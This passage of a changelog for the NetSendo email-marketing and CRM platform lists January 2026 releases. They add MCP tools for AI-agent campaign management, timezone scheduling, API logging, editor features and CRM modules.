- **Affiliate Admin Panel 403 Errors:**
  - Fixed 403 Forbidden errors when accessing affiliate management pages by implementing missing authorization policies.
  - Registered all policies in `AppServiceProvider.php`.

### Changed

- **Message Scheduling UX:**
  - **Smart Schedule Button:** The "Schedule" button now automatically switches the mode to "Schedule for later" and opens the settings tab, reducing clicks.
  - **Context-Aware Visibility:** Hidden the generic "Schedule" button when "Schedule for later" mode is already active to prevent confusion.
  - **User Guidance:** Added a prominent amber prompt "Select date and time" when scheduling mode is active but no date/time has been chosen yet.

## [1.7.10] – Short Description

**Release date:** 2026-01-19

### Added

- **Resend to Failed Subscribers:**
  - **Feature:** Added ability to resend messages specifically to subscribers who encountered delivery errors (e.g., due to sending limits).
  - **Backend:** New `resendToFailed()` method in `MessageController` that resets status from `failed` to `planned` for retry.
  - **UI Implementation:** Added "Resend to Failed" button in Message Statistics view (`Stats.vue`) which appears when failed messages are detected.
  - **Localization:** Full translations in PL and EN.

### Fixed

- **MCP Campaign Scheduling - Timezone Support:**
  - **Problem:** When external AI agents scheduled campaigns via MCP, messages were sent at incorrect times because user's timezone was not considered.
  - **Backend Fix:** Updated `MessageController::schedule()` to accept optional `timezone` parameter and convert user's local time to UTC before storing.
  - **Timezone Resolution:** Implements hierarchical timezone detection: Request → Campaign → User Profile → UTC.
  - **MCP Server Update:** Added `timezone` parameter to `schedule_campaign` tool with improved documentation.
  - **Package Update:** Bumped `@netsendo/mcp-client` to v1.3.0.

## [1.7.9] – Short Description

**Release date:** 2026-01-19

### Fixed

- **MCP Campaign Creation:**
  - **Tool Validation:** Fixed "missing channel" error by enhancing `create_campaign` tool with strict pre-validation and clear error messages requiring `channel` ('email' or 'sms').
  - **Agent Prompts:** Updated AI agent prompts (PL/EN) in `MCP.vue` to explicitly document the `channel` parameter requirement and distinguish between Email and SMS workflows.
  - **Package Distribution:** Bumped `@netsendo/mcp-client` to v1.1.0 to ensure client tools receive the updated schema.

- **SMS Provider Selection:**
  - **Dynamic Resolution:** Implemented hierarchical resolution for SMS providers (Message → List → Global Default), matching email mailbox logic.
  - **Database Migration:** Added `default_sms_provider_id` to `contact_lists` and `sms_provider_id` to `messages` tables.
  - **UI Implementation:** Added SMS provider selection dropdown in Message Creator (`Sms/Create.vue`) with source indicators (Global, List, Explicit).
  - **Localization:** Added translations for new SMS settings in PL and EN.

### Added

- **API Request Logging:**
  - **Infrastructure:** Implemented `ApiRequestLog` model and migration for storing full API request/response lifecycle.
  - **Middleware:** Added `LogApiRequest` middleware to logging all API v1 traffic asynchronously.
  - **Settings UI:** Added backend endpoints (`/settings/logs/api-requests`) for the log viewer to display API traffic statistics and details.
- **Recent Subscribers Trigger:**
  - **New Trigger Type:** Added "Recent Subscribers" trigger allowing messages to be sent only to users who subscribed within a specific timeframe (1-365 days).
  - **Configuration:** Implemented a slider and manual input interface for easy day selection in the message creation wizard.
  - **Filtering Logic:** Updated backend recipient filtering to strictly respect the subscription date window.
  - **Localization:** Full translations in PL, EN, DE, and ES.

## [1.7.8] – Short Description

**Release date:** 2026-01-18

### Added

- **MCP Campaign Tools:**
  - **Tool Enhancements:** Updated `create_campaign` tool description to clarify required parameters (channel, type) and workflow options.
  - **New Parameter:** Added optional `scheduled_at` parameter to `create_campaign` for one-step scheduled campaign creation.
  - **Type Definitions:** Updated `MessageCreateInput` interface to include `scheduled_at` support.
- **Message Statistics Error Modal:**
  - **Detailed View:** Implemented a clickable error column in the recipient list that opens a modal with the full, non-truncated error message.
  - **Copy Functionality:** Added a "Copy to Clipboard" button for quick error copying.
  - **Localization:** Added translation support for error details in PL and DE.

### Fixed

- **API Key Generation:** Fixed "CSRF token mismatch" error when generating new keys by replacing native `fetch` with `axios` implementation to ensure proper token handling.
- **Error Message Truncation:** Fixed an issue in Message Statistics where long error messages (e.g., SMTP connection failures) were truncated/hidden in the table view. Now accessible via the new details modal.

### Changed

## [1.7.7] – Short Description

**Release date:** 2026-01-18

### Added

- **MCP Tool Enhancements:**
  - **New Tool:** Added `list_placeholders` tool to the MCP server, allowing AI agents to retrieve a complete list of available system, custom, and special placeholders.
  - **Client Method:** Added `listPlaceholders()` method to `@netsendo/mcp-client` SDK.
  - **Enhanced Descriptions:** Updated tool descriptions for `create_campaign`, `send_email`, and `send_sms` to include detailed placeholder usage examples and workflow guidance.
  - **Vocative Support:** Added documentation for `[[!fname]]` (Polish vocative case) to MCP tools.

- **MCP Marketplace UI:**
  - **Placeholder Documentation:** Added a dedicated section listing standard, system, and gender-based placeholders with examples.
  - **AI Agent Prompt:** Added a "Technical Prompt" section with a one-click copy feature to help users configure their AI agents effectively.
  - **Localization:** Added full Polish (PL) and English (EN) translations for all new MCP sections.

### Fixed

- **Frontend Syntax Error:** Fixed `SyntaxError: Not allowed nest placeholder` in Vue i18n causing issues with gender-based placeholders (e.g., `{{male|female}}`) in code blocks. Implemented safe rendering using computed properties.
- **API Routes:** Added route aliases for `/api/v1/campaigns` ensuring backward compatibility by redirecting to `MessageController`.
- **Placeholder Consistency:** Standardized unsubscribe placeholder to `[[unsubscribe_link]]` (underscores) in System Email editor (`SystemEmail/Edit.vue`) to match the global application convention and fix redundancy.

### Changed

- **UI UX:** Simplified unsubscribe placeholder labels in PL and EN translations (removed redundant "link" word).

- **Message Sorting:** Fixed sorting by "Type" column in the messages list. Now properly applies secondary sorting by "Day" for autoresponder messages, ensuring they appear in numerical order (Day 1, Day 2, etc.) instead of random order.

### Changed

## [1.7.6] – Short Description

**Release date:** 2026-01-17

### Added

- **MCP Test Endpoint:**
  - **Public API:** Added `/api/mcp/test` endpoint allowing external applications (AI assistants) to verify API key validity and connection status.
  - **Documentation:** Updated `docs/mcp-server.md` with connection testing instructions and curl examples.
  - **Marketplace UI:** Added a "Test Connection" section to the `/marketplace/mcp` page with a ready-to-use curl command generator.

- **MCP Email Campaign & Automation:**
  - **Campaign Management:** Added MCP tools and API endpoints for full email campaign lifecycle:
    - Create, update, delete campaigns (messages).
    - Manage recipient lists and exclusions.
    - Schedule and send campaigns.
    - View campaign statistics.
  - **A/B Testing:** Implemented comprehensive A/B testing capabilities via MCP:
    - Create and manage A/B tests.
    - Support for multiple variants (Subject, Content, Sender, etc.).
    - Tools for start, end, and retrieve test results.
  - **Automation Funnels:** Added tools for managing automation sequences:
    - Create funnels with triggers (List Signup, Tag Added, etc.).
    - Add steps (Email, Delay, Condition).
    - Activate and pause funnels.
  - **Extended Client:** Updated `@netsendo/mcp-client` with 25 new tools and corresponding API methods.

- **MCP Key Management:**
  - **Encrypted Storage:** Implemented secure storage for MCP-designated API keys using Laravel's encryption. Plain keys are encrypted and stored in the database, allowing retrieval for automated testing.
  - **Hybrid Connection Testing:** Updated `mcp:test-connection` command to support both standard HTTP testing and internal fallback verification.
    - Automatically detects if `localhost` is unreachable (e.g., within Docker) and switches to internal API key validation.
    - Ensures reliable MCP status reporting across all environments (Local Docker, Hosted, Remote).
  - **Zero-Config Local Setup:** Local Docker environments no longer require manual `MCP_API_KEY` configuration in environment variables when an API key is marked as "Use for MCP".
  - **Database Integration:** Added `is_mcp` column to `api_keys` table to designate a specific API key for MCP usage, removing the need for `MCP_API_KEY` environment variable.
  - **API Key Editing:** Added functionality to edit existing API keys (rename, modify permissions, toggle MCP status).
  - **UI Improvements:** Updated API Keys settings page with:
    - MCP checkbox in "Create Key" modal.
    - Edit button and modal for existing keys.
    - specialized "MCP" badge for the designated key.
  - **Auto-Discovery:** Updated `McpStatusService` to automatically detect and use the database-configured MCP key for status checks and connections.

### Fixed

- **MCP Connection Test:** Fixed failure in Docker environments where internal networking prevented the test command from reaching the API endpoint. Added fallback mechanism to verify key validity directly against the database.

- **MCP Key for Existing API Keys:** Fixed issue where editing an existing API key to mark it as MCP would not allow connection testing because the plain key was not stored. Added an input field in the API Key edit modal to provide the plain key for encryption when marking an existing key as MCP.

- **Email Editor Image Editing:**
  - Fixed an issue where images in full HTML documents (e.g., templates with imported footers/inserts) were not editable in preview mode as they are rendered inside an iframe.
  - Implemented double-click handling for images within the preview iframe to open the image editing modal.
  - Added synchronization between the image editing modal and the preview iframe for real-time updates of image properties (width, alignment, float, margin, border-radius).
  - Added visual hover effects to clearly indicate editable images in preview mode.

- **Template Builder - CORS Image Proxy:**
  - Fixed thumbnail generation failing silently when templates contain external images from domains without CORS headers.
  - Implemented server-side image proxy (`api.templates.proxy-image`) that fetches external images and returns them with proper CORS headers.
  - Updated `Builder.vue` to automatically route external images through the proxy during thumbnail generation.
  - Added security measures: MIME type validation, file size limits (5MB), blocked local/internal URLs, and response caching (1 hour).
  - **Enhanced Reliability:** Added retry logic (2 retries), browser-like User-Agent/Referer headers, and improved error logging to resolve 502 Bad Gateway errors with strict external servers (e.g., WordPress).

## [1.7.5] – Short Description

**Release date:** 2026-01-17

### Added

- **MCP Remote Connection:**
  - **Remote Support:** Added capability to connect to remote NetSendo instances using `--url` and `--api-key` CLI arguments.
  - **Auto-Configuration:** New Artisan command `mcp:config` generates ready-to-use configuration for both local Docker and remote setups (detects environment automatically).
  - **Marketplace UI:** Updated `/marketplace/mcp` page with a tabbed interface offering tailored installation instructions for "Remote (npx)" and "Local (Docker)" workflows.
  - **Public Package:** Published `@netsendo/mcp-client` to npm registry for simplified one-command usage via `npx`.

- **MCP Server (Model Context Protocol):**
  - **AI Integration:** Implemented a full-featured MCP server allowing AI assistants (Claude, Cursor, VS Code) to interact directly with NetSendo.
  - **Core Capabilities:**
    - **16 Tools:** Manage subscribers (create/update/delete), contact lists, tags, send emails, send SMS, check status.
    - **2 Resources:** `netsendo://info` (instance capabilities) and `netsendo://stats` (quick dashboard overview).
    - **3 Prompts:** Pre-built AI workflows for `analyze_subscribers`, `send_newsletter`, and `cleanup_list`.
  - **Docker Integration:** Added dedicated `mcp` service to `docker-compose.yml` for seamless deployment.
  - **Documentation:**
    - Comprehensive `docs/mcp-server.md` user guide.
    - Technical `mcp/README.md` for developers.
    - Example configurations for Claude Desktop and Cursor IDE.
  - **Security:** Private API key authentication with standard NetSendo permissions.

- **MCP Status Indicator:**
  - **Visual Status:** Added a status indicator to the top navigation bar showing the current state of the MCP connection (Connected, Disconnected, or Not Configured).
  - **Connection Testing:** Implemented automated daily connection tests via `mcp:test-connection` Artisan command and a manual "Test Now" button in the UI.
  - **Database Tracking:** Added `mcp_status` table to store connection test history, version information, and API accessibility status.
  - **User Interface:** Created `McpStatusIndicator` Vue component with a detailed dropdown menu showing connection details, version, and last test time.
  - **Localization:** Full translations for MCP status messages and UI elements in EN, PL, DE, ES.

## [1.7.4] – Short Description

**Release date:** 2026-01-17

### Added

- **Global Search System:**
  - **Command Palette Interface:** Implemented a professional, slide-out search panel inspired by modern "Command Palette" interfaces (Raycast/Spotlight).
  - **Universal Access:** Activated via a compact search icon in the top navigation or keyboard shortcut `Cmd+K` (Mac) / `Ctrl+K` (Windows/Linux).
  - **Multi-Resource Search:** Intelligent search across 8 key areas:
    - **Contacts:** Search by name, email, phone.
    - **Companies:** Search by name, NIP, domain.
    - **Tasks:** Search by title, description.
    - **Messages & Media:** Search email/SMS subjects and media filenames/tags.
    - **Subscribers, Lists, Webinars:** Quick access to marketing assets.
  - **Smart Features:**
    - **Category Filtering:** Filter results by specific resource type with clickable chips.
    - **Search History:** Remembers last 5 search queries for quick access.
    - **Keyboard Navigation:** Full support for arrow keys (↑/↓) and Enter to navigate results without a mouse.
  - **Backend Performance:** Optimized `GlobalSearchController` with user-scoped queries and limits.
  - **Localization:** Full translations in PL.

- **CRM Tasks - Advanced Creation Flow:**
  - Implemented `TaskModal.vue`, a comprehensive modal for creating and editing CRM tasks with full support for task types (Call, Email, Meeting, Task, Follow-up), priorities, due dates, and descriptions.
  - Added "Add Task" button to the CRM Tasks dashboard (`/crm/tasks`) header for quick task creation.
  - Enhanced Contact Profile (`/crm/contacts/{id}`) with a direct "Task" button in the header and a dedicated "Add Task" button within the tasks section (which is now always visible).
  - Integrated `TaskModal` into both the Tasks dashboard and Contact Profile for a seamless user experience.

- **Signature Editor - Unification with Advanced Editor:**
  - Added comprehensive toolbar controls to `SignatureEditor.vue` (used for signatures and inserts) effectively mirroring `AdvancedEditor.vue`.
  - Added new formatting options: Strikethrough, Highlight color, Text Transform (uppercase/lowercase/capitalize), Headings (H1-H3), Blockquote, Code Block, Horizontal Rule.
  - Added full List support: Bullet Lists, Ordered Lists, and Indent/Outdent actions.
  - Added Emoji Picker with categorized selection.

- **Signature Editor - Advanced Image Management:**
  - Replaced the simple image URL input with the full-featured Image Modal from `AdvancedEditor`.
  - **Media Browser:** Direct access to Media Library for selecting images and logos.
  - **Direct Upload:** Drag-and-drop image upload capability directly within the editor.
  - **Advanced Styling:** Added controls for Image Float (text wrapping), Margin, Border Radius, and Image Linking.
  - Preserved image resizing capabilities.

### Fixed

- **Global Search:**
  - Fixed `500 Server Error` caused by invalid column references (`messages.name`, `webinars.title`) and optimized search query scoping.

- **Media Browser Integration:**
  - Fixed an issue in `SignatureEditor.vue` where the media browser was attempting to use an incorrect API endpoint structure.
  - Updated `openMediaBrowser` and `openLogoBrowser` to use the correct `media.search` route and response format, ensuring consistent behavior with `AdvancedEditor`.

- **Tracked Links - Duplicate URL Handling:**
  - Fixed `UniqueConstraintViolationException` when saving tracked links that contain duplicate URLs (e.g., when pasting content from Word).
  - Updated `MessageController` to use `updateOrCreate` for tracked links to handle duplicates gracefully.

- **WYSIWYG Editor - Insert/Signature Compatibility:**
  - Fixed issue where inserting signatures or inserts containing tables into email messages would switch the editor from WYSIWYG mode to HTML/preview mode, losing visual editing capability.
  - Updated `isFullHtmlDocument` detection in `AdvancedEditor.vue` to NOT treat simple tables as full HTML documents.
  - Tables created in the Signature/Insert editor are now fully editable in the Message editor.

### Added

- **WYSIWYG Editor - Table Support:**
  - Added table support to `AdvancedEditor.vue` (used for email messages) to match `SignatureEditor.vue` functionality.
  - New "Insert Table" button in the toolbar creates a 3x3 table with header row.
  - Table editing controls appear when a table is selected: add/delete rows, add/delete columns, merge cells, delete table.
  - Full table styling for both light and dark modes.

## [1.7.3] – Short Description

**Release date:** 2026-01-16

### Added

- **Global Date/Time Localization:**
  - Dates and times now display in the user's selected language format (en-US, de-DE, es-ES, pl-PL).
  - Updated `useDateTime.js` composable with automatic locale detection from i18n.
  - Added `formatCurrency` and `formatNumber` helpers for locale-aware number formatting.
  - Added locale-aware relative time strings ("just now", "5 minutes ago", etc.) for all 4 languages.
  - Added localized greeting messages (Good morning/afternoon/evening) for all 4 languages.
  - Updated 24+ components: CRM Dashboard, Tasks, Companies, Contacts, Media, Webinars, Forms, Subscriber tabs, Profit/Affiliate, Partner, Funnels, Settings/Backup.

- **WYSIWYG Editor - List Indentation:**
  - Added "Increase Indent" and "Decrease Indent" buttons to the editor toolbar.
  - Implemented keyboard shortcuts for list indentation (Tab / Shift+Tab).
  - Updated list icons for better visibility.
  - Added translations for indentation actions in PL, EN, DE, ES.

- **Iterative Image Compression:**
  - Implemented smart iterative compression algorithm that automatically adjusts image quality and dimensions to ensure uploaded images are within the 10MB server limit.
  - Added intelligent retry logic that progressively reduces quality (down to 0.30) and scales down image (down to 35%) if necessary.
  - Added user feedback mechanism to alert when files cannot be compressed enough to meet the 10MB limit.
  - Added `files_too_large` translations in PL, EN, DE, ES.

- **Email Image Processing:**
  - Implemented `EmailImageService` to automatically convert images with `img_to_b64` class to inline base64 enabled images.
  - Updated `SendEmailJob` to process inline images before sending, improving compatibility with email clients like Onet.
  - Added configuration options in `netsendo.php` for controlling inline image conversion active state, maximum size limit (default 500KB), and fetch timeout (default 10s).

- **User Time Format Preference:**
  - Implemented user setting for preferred time format (24-hour vs 12-hour with AM/PM).
  - Added new "Time Format" dropdown in Profile Information settings.
  - Updates all time displays across the application (Dashboard, Lists, Tables, Template Builder) to respect the user's choice.
  - Full translations for new settings in PL, EN, DE, ES.

### Changed

- **Locale-Aware Formatting:**
  - Standardized currency formatting across the entire application to use locale-aware `Intl.NumberFormat`.
  - Updated key components: `ProductPickerModal`, `WebinarProductPanel`, `BlockEditor`, `Funnels/Stats`, `Crm/Contacts/Show`, `Settings/Backup`, `Webinars/Analytics`, and all `Profit/Affiliate` & `Partner` views.
  - Improved display of prices and monetary values consistent with user's selected language.

### Fixed

- **WYSIWYG List Formatting:**
  - Fixed issue where bullet points and numbered lists were not displaying correctly due to missing CSS styles.
  - Added explicit list styling to `TiptapEditor`, `AdvancedEditor`, and `SignatureEditor`.
  - Fixed email export to include inline styles for lists, ensuring correct rendering in email clients.

- **Media Upload:**
  - Fixed 422 error when uploading images that undergo client-side compression.
  - Updated validation logic in `MediaController` to use `mimetypes` instead of `mimes`, ensuring correct type detection for Blob-created files (canvas compression output).

## [1.7.2] – Short Description

**Release date:** 2026-01-16

### Added

- **Image Auto-Compression:**
  - **Client-Side Compression:** Implemented automatic compression for images larger than 1MB using Canvas API before upload.
  - **Smart Resizing:** Automatically resizes large images to max 2048px dimensions while preserving aspect ratio.
  - **UI Feedback:** Added real-time compression progress bar and stats showing saved storage space.
  - **Optimization:** Reduces server load and upload bandwidth usage by processing images in the browser.
  - **Localization:** Full translations in PL, EN, DE, ES.

- **Company Data Lookup (Poland):**
  - **Automatic Data Retrieval:** Implemented automatic company data fetching for Polish companies using NIP or REGON numbers.
  - **Biała Lista VAT Integration:** Integrated with the official Ministry of Finance "Biała Lista VAT" API (mf.gov.pl) for accurate and free data retrieval.
  - **CRM Integration:** Added lookup functionality directly to Company Create and Edit forms.
  - **Smart Form Filling:** Automatically populates Company Name, Address, City, Postal Code, and VAT Status based on fetched data.
  - **Validation:** Added real-time validation for NIP (10 digits + checksum) and REGON (9/14 digits) formats.
  - **Backend:** New `PolishCompanyLookupService`, `CompanyLookupController`, and `/crm/companies/lookup` endpoint.
  - **Database:** Added `country`, `nip`, `regon` columns to `crm_companies` table.
  - **Localization:** Full translations for lookup features in PL, EN, DE, ES.

- **Configurable Bounce Management:**
  - Users can now configure the **soft bounce threshold** (number of soft bounces before marking as bounced, default: 3).
  - Users can choose the **bounce scope** - whether to apply bounce status per-list (recommended) or globally on the subscriber.
  - New settings available in Mailing List Edit, Create, and Default Settings pages.

- **Delete Unconfirmed Addresses:**
  - Implemented automatic deletion of unconfirmed subscribers after a configurable number of days.
  - New `delete_unconfirmed_after_days` setting in mailing list subscription settings (default: 7 days).
  - Added UI input field for configuring the retention period in Edit, Create, and Default Settings pages.
  - Backend logic added to `CronScheduleService::runDailyMaintenance()` for daily cleanup.
  - Full translations in PL and EN.

- **Email Funnels - Enhanced Visual Builder:**
  - Added 4 new step types: **SMS** (160 char limit), **Wait Until** (specific date/time), **Goal** (conversion tracking), **Split** (A/B testing).
  - Implemented **Undo/Redo** functionality (Ctrl+Z/Y) with 50-state history.
  - Added **Zoom controls** (zoom in/out/fit) and canvas toolbar.
  - Keyboard shortcuts: Delete node, Escape to deselect.
  - Configuration panels for all 10 step types.

- **Email Funnels - A/B Testing System:**
  - New database tables: `funnel_ab_tests`, `funnel_ab_variants`, `funnel_ab_enrollments`.
  - `ABTestService` with weighted random distribution algorithm for variant selection.
  - Auto-winner detection (10% lift threshold, 30 min samples per variant).
  - `executeSplitStep()` and `executeGoalStep()` handlers in `FunnelExecutionService`.
  - Conversion tracking for Goal steps records to active A/B tests.

- **Email Funnels - Advanced Analytics:**
  - Enhanced Stats page with tabbed interface (Overview / Steps / A/B Tests).
  - Step-by-step conversion rates and drop-off analysis.
  - Time-to-completion metrics (avg/min/max/median).
  - A/B test performance dashboard with variant comparison.

- **Email Funnels - Template System:**
  - New `funnel_templates` table with 8 categories (welcome, reengagement, launch, cart_abandonment, webinar, onboarding, sales, custom).
  - `FunnelTemplateService` for export/import functionality.
  - 3 pre-built system templates: Welcome Sequence, Re-engagement, Product Launch.
  - `TemplateGallery.vue` modal component with category filtering.
  - Routes: `/funnel-templates` gallery, `/funnels/{id}/export-template`.

- **Email Funnels - Subscriber Management:**
  - New **Subscriber Management** tab in Funnel Stats with filtering and pagination.
  - Ability to manually **Pause/Resume** subscriber progression.
  - **Advance/Rewind** functionality to manually move subscribers between steps.
  - **Remove** subscriber from funnel action.
  - `FunnelSubscribersController` with comprehensive API endpoints.

- **Email Funnels - Goal Tracking:**
  - Dedicated **Goals** tab in Stats with revenue dashboard.
  - **Revenue Tracking:** Calculate and display total revenue generated by funnel.
  - **Goal Conversions:** Track specific goal steps (Purchase, Signup, Custom) with value.
  - **Webhook Support:** New endpoint `/api/funnel/goal/convert` for external goal conversions (e.g., from Stripe/WooCommerce).
  - Breakdown of conversions by funnel step and source.

- **Email Funnels - Enhanced Webhooks:**
  - **Retry Logic:** Automatic retries (3 attempts) with exponential backoff for failed webhooks.
  - **Variable Substitution:** Support for dynamic placeholders (e.g., `{{subscriber.email}}`, `{{funnel.name}}`) in webhook payload.
  - **Custom Headers:** Support for custom HTTP headers and authentication (API Key, Basic Auth).
  - **Response Handling:** Option to store webhook responses for conditional logic.
  - Support for all standard HTTP methods (POST, GET, PUT, PATCH, DELETE).

- **Email Funnels - Testing Suite:**
  - Added comprehensive **Feature Tests** for Funnel Controller (CRUD, security, validation).
  - Added **Unit Tests** for `FunnelExecutionService` covering global logic, conditions, and actions.
  - Added **Unit Tests** for `WebhookService` verifying retry logic and payload construction.
  - Configured test environment for isolated execution.

### Fixed

- **System Emails:** Fixed missing welcome email for new subscribers when double opt-in is disabled.
  - Added new `subscription_welcome` system email template.
  - New subscribers without double opt-in now receive a welcome email immediately after signup.
  - Resubscribers (already active) continue to receive `already_active_resubscribe`.
  - Resubscribers (previously inactive/unsubscribed) continue to receive `inactive_resubscribe`.

- **Bounce Management:** Fixed the bounce analysis feature to properly function according to list settings.
  - Bounce status is now applied per-list (in `contact_list_subscriber` pivot table) instead of globally on the subscriber.
  - The `bounce_analysis` setting on each mailing list is now respected - bounces are only processed for lists with this setting enabled.
  - Soft bounces now increment a counter and mark the subscriber as bounced only after 3 soft bounces (previously ignored).
  - Hard bounces continue to immediately mark the subscriber as bounced.
  - Added `soft_bounce_count` column to track soft bounce occurrences per subscriber-list relationship.

## [1.7.1] – Short Description

**Release date:** 2026-01-15

### Added

- **International Names Support:**
  - Added full vocative case support for international names (US, UK, DE, FR, IT, ES, CZ, SK).
  - Implemented specific vocative mappings for **Czech (CZ)** names (e.g., Jan -> Jane).
  - Configured default vocative behavior (Nominative = Vocative) for other supported languages.
  - Added migration `fill_missing_vocatives` to backfill missing data for existing names.

### Added

- **CRM Sales Automation System:**
  - **Triggers:** Implemented 5 new CRM triggers: Deal Stage Changed, Deal Won, Deal Created, Task Completed, and Contact Created.
  - **Actions:** Added comprehensive CRM actions including Create Task, Update Score, Update Deal Stage, Assign Owner, Convert to Contact, and Log Activity.
  - **Conditions:** Added logic for evaluating CRM-specific conditions (Pipeline Stage, Deal Value, Score Threshold, Contact Status, Idle Days).
  - **Idle Deal Detection:** Created `crm:process-idle-deals` scheduled job to detect and trigger automations for deals inactive for X days.
  - **UI Integration:** Extended Automation Builder with dedicated configuration components for all new CRM triggers and actions.
  - **Testing:** Added `CrmAutomationTriggerTest` covering 8 key scenarios for CRM automation logic.
  - **Localization:** Full translations in PL, EN, DE, ES for all CRM automation features (+160 new keys).

- **CRM Email Sending:**
  - **Direct Email:** Implemented "Send Email" functionality directly from CRM Contact profile page.
  - **Composer Modal:** New rich modal interface for composing emails with subject and body.
  - **Mailbox Selection:** Ability to choose sender identity (Mailbox) if multiple are available.
  - **Activity Tracking:** Automatically logs sent emails to the contact's activity timeline.
  - **Backend:** New `sendEmail` endpoint in `CrmContactController` utilizing `MailProviderService`.

- **Automatic Gender Detection:**
  - **CSV Import:** Implemented automatic gender detection during subscriber import from CSV files. If gender is missing, it's inferred from the first name.
  - **API Support:** Added automatic gender detection to Subscriber API endpoints (`POST /api/v1/subscribers` and `POST /api/v1/subscribers/batch`).

- **Test Message Personalization:**
  - Implemented automatic subscriber lookup by email address when sending test messages.
  - Test emails now support dynamic placeholders like `{{male|female}}` (gender forms) and `[[!fname]]` (vocative) when the recipient email exists in the subscriber database.

### Fixed

- **Name Database:** Fixed missing vocative forms (e.g., `[[!fname]]` returning original name instead of vocative) on production environments by adding a missing migration for `PolishNamesSeeder`.

### Improved

- **System Email Editor & UI:**
  - **Interactive Placeholders:** Replaced static codes with a functional toolbar in System Email editor. Users can now click to insert variables into content/subject or copy to clipboard.
  - **Dark Mode Contrast:** Fixed visibility issues for input fields (`TextInput`) and country search (`PhoneInput`) in dark mode by adjusting background and text colors.
  - **Vocative Placeholder:** Added documented support for `[[!fname]]` (vocative form) in the system email editor.

## [1.7.0] – CRM Module & Kanban Enhancements

**Release date:** 2026-01-15

### Added

- **CRM Module (Sales):**
  - **Core System:** Complete CRM implementation with Companies, Contacts, Deals, Pipelines, Tasks, and Activities.
  - **Kanban Board:** Interactive drag-and-drop Deal management with customizable pipelines and stages.
  - **Contact & Company Profiles:** Deep integration with NetSendo Subscribers, activity timelines, notes, and task associations.
  - **Task Management:** Dedicated task views (Overdue, Today, Upcoming) with filtering and entity linking.
  - **CSV Import:** Built-in importer with column mapping, preview, and deduplication logic.
  - **UI/UX:** Premium high-performance Vue 3 interface with "CRM Sales" sidebar section.
  - **Backend:** 7 new Eloquent models, polymorphic activity tracking, and optimized database schema.

- **Kanban Board Visual Feedback:**
  - Added visual highlighting when dragging deals over columns in the Kanban board.
  - Columns now display indigo ring and background when a deal hovers over them.
  - Prevents highlighting when dragging over the deal's current column.
  - Smooth transition animations for better user experience.

- **Message ID Search:**
  - Extended search functionality in email and SMS message lists to support searching by message ID in addition to subject.
  - Updated `MessageController.php` and `SmsController.php` to include ID in search query.

- **Searchable List Filter:**
  - Replaced static dropdown with searchable list picker in email and SMS message filters.
  - Users can now filter lists by name or ID, making it easier to find specific lists when managing many.
  - Added list ID display (#ID) next to each list name in the dropdown.
  - Full translations in PL, EN, DE, ES.

- **WYSIWYG Editor - Image Resize Drag Handles:**
  - Added drag-to-resize functionality for images in the WYSIWYG editor.
  - Users can click on an image to select it and drag the corner handles to resize proportionally.
  - Width percentage indicator displayed during resize.
  - Double-click on image opens the edit modal with current settings (synced with drag-resized width).
  - Implemented custom `ResizableImageView` NodeView component with full CSS styling for resize handles.

- **WYSIWYG Editor - Text Case Formatting:**
  - Added text-transform functionality (uppercase, lowercase, capitalize) to the WYSIWYG editor.
  - New toolbar button with dropdown menu for selecting text case options.
  - Custom `TextTransform` Tiptap extension using CSS `text-transform` property.
  - Full translations in PL, EN, DE, ES.

- **WYSIWYG Editor - Font Size Support:**
  - Enhanced font size picker to display the currently selected size directly on the toolbar button.
  - Added "Default" option to easily reset font size to the default value.
  - Improved visual feedback with highlighting for the active font size in the dropdown.
  - Added translations for the new "Default" option in PL, EN, DE, ES.

- **SMS Test Send:**
  - Added "Send Test SMS" button to SMS campaign creation page, mirroring the existing email test functionality.
  - New modal interface for entering test phone number with content preview.
  - Backend `SmsController@test` method with placeholder substitution using sample data when no subscriber is selected.
  - Detailed logging for successful sends and errors.
  - Full translations in PL, EN, DE, ES.

- **CRM Automation & Events:**
  - Implemented event-driven architecture for CRM: `CrmDealStageChanged`, `CrmTaskOverdue`, `CrmContactReplied`.
  - Added `CrmEventListener` to trigger automations and notifications based on CRM activities.
  - New Artisan command `crm:check-overdue-tasks` for detecting and notifying about overdue tasks.
  - Added `overdue_notified` flag to `crm_tasks` table to prevent duplicate notifications.
  - Full translations for CRM module in all supported languages (PL, EN, ES).

### Fixed

- **CRM Kanban Drag-and-Drop:**
  - Fixed "All Inertia requests must receive a valid Inertia response, however a plain JSON response was received" error when dragging deals between columns.
  - Changed `CrmDealController@updateStage` to return `RedirectResponse` instead of `JsonResponse` for proper Inertia compatibility.

- **CRM Module Fixes:**
  - Fixed 500 Internal Server Error in CRM controllers caused by column name mismatch (`admin_id` replaced with `admin_user_id`).
  - Fixed "Page not found" errors by creating missing Vue pages: `Deals/Index.vue` (Kanban board), `Companies/Create.vue`, `Companies/Show.vue`, and `Companies/Edit.vue`.
  - Fixed sidebar navigation to use valid route names for correct active state detection.
  - Fixed `UniqueConstraintViolationException` when creating a CRM contact for an existing subscriber email by using `firstOrCreate` logic to prevent duplicates.

- **Media Library - Bulk Upload 500 Error:**
  - Fixed critical 500 Internal Server Error when uploading images to the Media Library on servers without PHP GD extension.
  - Added `function_exists()` checks for all GD functions (`imagecreatefromjpeg`, `imagecreatefrompng`, `imagecreatefromgif`, `imagecreatefromwebp`, `imagesx`, `imagesy`, `imagecolorat`, `imagedestroy`) in `ColorExtractionService.php`.
  - Image uploads now work gracefully without GD extension - color extraction is simply skipped if GD is unavailable.

- **AI Assistant - Microphone Support:**
  - Fixed `TypeError: i(...) is not a function` when using voice dictation in AI Assistants (Message, Subject, SMS, Template Builder).
  - Updated `useSpeechRecognition.js` composable to correctly export `toggleListening` function and `interimTranscript` ref, which were missing but expected by consumer components.

### Changed

- **Documentation:**
  - Added PHP GD extension to README.md requirements section with note explaining it's optional for color extraction feature.

## [1.6.9] – Short Description

**Release date:** 2026-01-14

### Added

- **Enterprise Media Library:**
  - **Media Library Page (`/media`):** Centralized asset management with drag-and-drop upload, filtering by brand/type/folder, search functionality, bulk selection, and grid display.
  - **Brand Management Page (`/brands`):** Create and manage brands with logos, descriptions, and color palettes.
  - **Automatic Color Extraction:** Native GD library k-means clustering algorithm extracts 8 dominant colors from uploaded images automatically.
  - **WYSIWYG Components (Prepared):**
    - `MediaBrowser.vue`: Modal component for selecting images from the library within the WYSIWYG editor.
    - `ColorPalettePicker.vue`: Color picker with tabs for brand colors, media-extracted colors, and custom color input.
  - **Database Schema:** New tables: `media_folders`, `brands`, `media`, `media_colors`, `brand_palettes`.
